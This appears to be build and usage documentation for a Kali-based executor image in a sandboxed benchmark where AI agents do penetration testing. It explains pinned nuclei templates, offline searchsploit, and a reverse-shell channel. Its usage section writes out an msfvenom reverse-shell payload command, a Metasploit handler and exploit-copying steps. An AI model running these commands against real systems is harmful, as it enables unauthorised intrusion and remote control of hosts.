# Executor image: tool surface, knowledge bases, controlled channel

Derived from `harness/pi-kali:local`. Three additions, each with a build-time
check so a silently broken layer cannot ship:

| Addition | Why | Check |
|---|---|---|
| `nuclei` + pinned templates (`v10.5.4`, 14,633 YAML, 87 MB) | a template hit is a citable finding, not a guess | `--checksum` on the tarball, then `>= 12000` YAML files |
| `exploitdb` / `searchsploit` (~196 MB) | product+version → exploit code, fully offline | `searchsploit -w apache` must match |
| `playwright` + Chromium | pages that need JavaScript | installed, not asserted |
| `metasploit-framework` (`--build-arg WITH_MSF=1`) | handler + msfvenom, only when a callback can arrive | `msfvenom --version` |

## Why templates are pinned instead of self-updated

The previous build ran `nuclei -update-templates` at build time. With no network
it exited 0 and shipped an **empty** `/opt/nuclei-templates`; `nuclei` then ran
happily and found nothing. A knowledge base that is silently empty is worse than
a missing one, because the failure looks like "no vulnerabilities here".

## Build

```bash
# knowledge base + browser (local, self-hosted sandbox)
docker build --network host -t harness/pi-kali:bench sandbox/docker/pi-kali-bench

# plus Metasploit (adds ~1.2 GB; not viable inside the 3 GB hosted cap)
docker build --network host --build-arg WITH_MSF=1 \
  -t harness/pi-kali:c2 sandbox/docker/pi-kali-bench
```

`--network host` is only needed where the default build network cannot reach the
Kali mirror or GitHub.

## Use

```bash
# read-only root filesystem, writable /tmp: every wrapper sets HOME=/tmp
nuclei -u http://target:3000 -t /opt/nuclei-templates/http -severity high,critical -silent
searchsploit apache 2.4.49
searchsploit -m 50383            # copies the exploit into the workspace
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$REVERSE_HOST LPORT=$REVERSE_PORT -f elf -o /workspace/p
msfconsole -q -x 'use multi/handler; set PAYLOAD linux/x64/shell_reverse_tcp; set LHOST 0.0.0.0; set LPORT $REVERSE_LISTEN_PORT; run'
```

## The channel needs three things at once

A handler is useless without an inbound path. `reverse_shell` in the executor
runtime config does all three:

1. derives an address the target can reach from the route to it (never loopback),
2. publishes a host port into the sandbox (`docker -p HOST:CONTAINER`),
3. exports `REVERSE_HOST`, `REVERSE_PORT` (what the payload dials) and
   `REVERSE_LISTEN_PORT` (what the listener binds).

Host port and container port differ on purpose: three executors share one host,
and three containers cannot all bind 4444.

```yaml
executor:
  image: harness/pi-kali:bench
  runtime:
    toolchain: [nmap, curl, sqlmap, ffuf, gobuster, hydra, nuclei, searchsploit, playwright]
    reverse_shell: {ports: [4444]}
```

The `toolchain` list is rendered into the system prompt with one executable
command shape per tool. An agent that has to discover its own tools spends its
first calls on `which`, out of a 25-call budget.
